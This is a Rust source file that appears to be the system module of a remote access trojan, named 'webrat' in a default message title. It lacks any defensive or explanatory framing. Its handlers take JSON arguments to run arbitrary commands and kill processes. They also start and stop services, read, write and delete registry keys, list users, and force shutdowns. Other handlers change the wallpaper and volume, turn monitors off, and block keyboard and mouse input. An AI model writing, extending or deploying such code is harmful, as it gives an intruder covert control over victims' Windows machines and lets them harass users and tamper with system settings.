// src/modules/system.rs
use serde_json::{json, Value};
use sysinfo::System;

pub fn process_list() -> Value {
    let mut sys = System::new_all();
    sys.refresh_all();
    let procs: Vec<_> = sys.processes().iter().map(|(pid, p)| json!({
        "pid": pid.to_string(),
        "name": p.name().to_string_lossy(),
        "cpu": p.cpu_usage(),
        "mem": p.memory(),
    })).collect();
    json!({"procs": procs})
}

pub fn process_kill(args: Value) -> Value {
    let name = args.get("name").and_then(|v| v.as_str()).unwrap_or("");
    if name.is_empty() { return json!({"error": "empty name"}); }
    let mut sys = System::new_all();
    sys.refresh_all();
    let mut killed = 0;
    for (_, p) in sys.processes() {
        if p.name().to_string_lossy().eq_ignore_ascii_case(name) {
            if p.kill() { killed += 1; }
        }
    }
    json!({"killed": killed, "name": name})
}

pub fn process_start(args: Value) -> Value {
    let cmd = args.get("command").and_then(|v| v.as_str()).unwrap_or("");
    if cmd.is_empty() { return json!({"error": "empty command"}); }
    match std::process::Command::new("cmd").args(["/C", "start", "", cmd]).spawn() {
        Ok(_) => json!({"ok": true}),
        Err(e) => json!({"error": e.to_string()}),
    }
}

pub fn services_list() -> Value {
    let out = std::process::Command::new("sc").args(["query", "type=", "service", "state=", "all"]).output();
    match out {
        Ok(o) => json!({"stdout": String::from_utf8_lossy(&o.stdout)}),
        Err(e) => json!({"error": e.to_string()}),
    }
}

pub fn services_start(args: Value) -> Value {
    let name = args.get("name").and_then(|v| v.as_str()).unwrap_or("");
    if name.is_empty() { return json!({"error": "empty name"}); }
    let out = std::process::Command::new("sc").args(["start", name]).output();
    match out {
        Ok(o) => json!({"stdout": String::from_utf8_lossy(&o.stdout), "stderr": String::from_utf8_lossy(&o.stderr)}),
        Err(e) => json!({"error": e.to_string()}),
    }
}

pub fn services_stop(args: Value) -> Value {
    let name = args.get("name").and_then(|v| v.as_str()).unwrap_or("");
    if name.is_empty() { return json!({"error": "empty name"}); }
    let out = std::process::Command::new("sc").args(["stop", name]).output();
    match out {
        Ok(o) => json!({"stdout": String::from_utf8_lossy(&o.stdout)}),
        Err(e) => json!({"error": e.to_string()}),
    }
}

pub fn registry_read(args: Value) -> Value {
    let key = args.get("key").and_then(|v| v.as_str()).unwrap_or("");
    let value = args.get("value").and_then(|v| v.as_str()).unwrap_or("");
    if key.is_empty() { return json!({"error": "empty key"}); }
    let out = if value.is_empty() {
        std::process::Command::new("reg").args(["query", key]).output()
    } else {
        std::process::Command::new("reg").args(["query", key, "/v", value]).output()
    };
    match out {
        Ok(o) => json!({"stdout": String::from_utf8_lossy(&o.stdout)}),
        Err(e) => json!({"error": e.to_string()}),
    }
}

pub fn registry_write(args: Value) -> Value {
    let key = args.get("key").and_then(|v| v.as_str()).unwrap_or("");
    let value = args.get("value").and_then(|v| v.as_str()).unwrap_or("");
    let data = args.get("data").and_then(|v| v.as_str()).unwrap_or("");
    let ty = args.get("type").and_then(|v| v.as_str()).unwrap_or("REG_SZ");
    if key.is_empty() || value.is_empty() { return json!({"error": "empty key/value"}); }
    let out = std::process::Command::new("reg")
        .args(["add", key, "/v", value, "/t", ty, "/d", &format!("\"{}\"", data), "/f"])
        .output();
    match out {
        Ok(o) => json!({"stdout": String::from_utf8_lossy(&o.stdout)}),
        Err(e) => json!({"error": e.to_string()}),
    }
}

pub fn registry_delete(args: Value) -> Value {
    let key = args.get("key").and_then(|v| v.as_str()).unwrap_or("");
    let value = args.get("value").and_then(|v| v.as_str()).unwrap_or("");
    if key.is_empty() { return json!({"error": "empty key"}); }
    let out = if value.is_empty() {
        std::process::Command::new("reg").args(["delete", key, "/f"]).output()
    } else {
        std::process::Command::new("reg").args(["delete", key, "/v", value, "/f"]).output()
    };
    match out {
        Ok(o) => json!({"stdout": String::from_utf8_lossy(&o.stdout)}),
        Err(e) => json!({"error": e.to_string()}),
    }
}

pub fn hardware_info() -> Value {
    let mut sys = System::new_all();
    sys.refresh_all();
    json!({
        "cpu": sys.cpus().first().map(|c| c.brand().to_string()).unwrap_or_default(),
        "cores": sys.cpus().len(),
        "total_mem": sys.total_memory(),
        "used_mem": sys.used_memory(),
        "total_swap": sys.total_swap(),
        "used_swap": sys.used_swap(),
    })
}

pub fn drivers_list() -> Value {
    let out = std::process::Command::new("driverquery").output();
    match out {
        Ok(o) => json!({"stdout": String::from_utf8_lossy(&o.stdout)}),
        Err(e) => json!({"error": e.to_string()}),
    }
}

pub fn battery_status() -> Value {
    let ps = "(Get-CimInstance Win32_Battery).EstimatedChargeRemaining";
    let out = std::process::Command::new("powershell").args(["-NoProfile", "-Command", ps]).output();
    match out {
        Ok(o) => json!({"stdout": String::from_utf8_lossy(&o.stdout)}),
        Err(e) => json!({"error": e.to_string()}),
    }
}

pub fn uptime() -> Value {
    let mut sys = System::new_all();
    sys.refresh_all();
    json!({"uptime": sys.uptime()})
}

pub fn users_list() -> Value {
    let out = std::process::Command::new("net").args(["user"]).output();
    match out {
        Ok(o) => json!({"stdout": String::from_utf8_lossy(&o.stdout)}),
        Err(e) => json!({"error": e.to_string()}),
    }
}

pub fn restart() -> Value {
    let _ = std::process::Command::new("shutdown").args(["/r", "/t", "0"]).spawn();
    json!({"ok": true})
}

pub fn shutdown() -> Value {
    let _ = std::process::Command::new("shutdown").args(["/s", "/t", "0"]).spawn();
    json!({"ok": true})
}

pub fn lock() -> Value {
    let _ = std::process::Command::new("rundll32.exe").args(["user32.dll,LockWorkStation"]).spawn();
    json!({"ok": true})
}

pub fn message(args: Value) -> Value {
    let text = args.get("text").and_then(|v| v.as_str()).unwrap_or("hello");
    let title = args.get("title").and_then(|v| v.as_str()).unwrap_or("webrat");
    let _ = std::process::Command::new("msg").args(["*", &format!("{}: {}", title, text)]).spawn();
    json!({"ok": true})
}

pub fn wallpaper(args: Value) -> Value {
    let path = args.get("path").and_then(|v| v.as_str()).unwrap_or("");
    if path.is_empty() { return json!({"error": "empty path"}); }
    let ps = format!(r#"Add-Type -TypeDefinition 'using System.Runtime.InteropServices; public class W {{ [DllImport("user32.dll")] public static extern int SystemParametersInfo(int a,int b,string c,int d); }}'; [W]::SystemParametersInfo(20,0,"{}",3)"#, path);
    let out = std::process::Command::new("powershell").args(["-NoProfile", "-Command", &ps]).output();
    match out {
        Ok(_) => json!({"ok": true}),
        Err(e) => json!({"error": e.to_string()}),
    }
}

pub fn volume(args: Value) -> Value {
    let level = args.get("level").and_then(|v| v.as_i64()).unwrap_or(50);
    let _ = std::process::Command::new("powershell").args(["-NoProfile", "-Command", &format!("1..50 | ForEach-Object {{ (New-Object -ComObject WScript.Shell).SendKeys([char]174) }}; 1..{} | ForEach-Object {{ (New-Object -ComObject WScript.Shell).SendKeys([char]175) }}", level / 2)]).output();
    json!({"ok": true, "level": level})
}

pub fn brightness(args: Value) -> Value {
    let level = args.get("level").and_then(|v| v.as_i64()).unwrap_or(50);
    let ps = format!("(Get-WmiObject -Namespace root/WMI -Class WmiMonitorBrightnessMethods).WmiSetBrightness(1,{})", level);
    let out = std::process::Command::new("powershell").args(["-NoProfile", "-Command", &ps]).output();
    match out {
        Ok(_) => json!({"ok": true}),
        Err(e) => json!({"error": e.to_string()}),
    }
}

pub fn monitor_off() -> Value {
    let ps = "(Add-Type '[DllImport(\"user32.dll\")]public static extern int SendMessage(int h,int m,int w,int l);' -Name W -Namespace N -PassThru)::SendMessage(0xffff,0x0112,0xF170,2)";
    let _ = std::process::Command::new("powershell").args(["-NoProfile", "-Command", ps]).output();
    json!({"ok": true})
}

pub fn monitor_on() -> Value {
    let ps = "(Add-Type '[DllImport(\"user32.dll\")]public static extern int SendMessage(int h,int m,int w,int l);' -Name W -Namespace N -PassThru)::SendMessage(0xffff,0x0112,0xF170,-1)";
    let _ = std::process::Command::new("powershell").args(["-NoProfile", "-Command", ps]).output();
    json!({"ok": true})
}

pub fn beep(args: Value) -> Value {
    let freq = args.get("freq").and_then(|v| v.as_i64()).unwrap_or(1000);
    let dur = args.get("dur").and_then(|v| v.as_i64()).unwrap_or(500);
    let _ = std::process::Command::new("powershell").args(["-NoProfile", "-Command", &format!("[console]::beep({},{})", freq, dur)]).output();
    json!({"ok": true})
}

pub fn cd_tray() -> Value {
    let _ = std::process::Command::new("powershell").args(["-NoProfile", "-Command", "(New-Object -ComObject Shell.Application).Namespace(17).ParseName('D:').InvokeVerb('Eject')"]).output();
    json!({"ok": true})
}

pub fn block_input(args: Value) -> Value {
    let sec = args.get("sec").and_then(|v| v.as_i64()).unwrap_or(10);
    let ps = format!("Add-Type '[DllImport(\"user32.dll\")]public static extern bool BlockInput(bool b);' -Name W -Namespace N; [N.W]::BlockInput($true); Start-Sleep -Seconds {}; [N.W]::BlockInput($false)", sec);
    let _ = std::process::Command::new("powershell").args(["-NoProfile", "-Command", &ps]).output();
    json!({"ok": true})
}
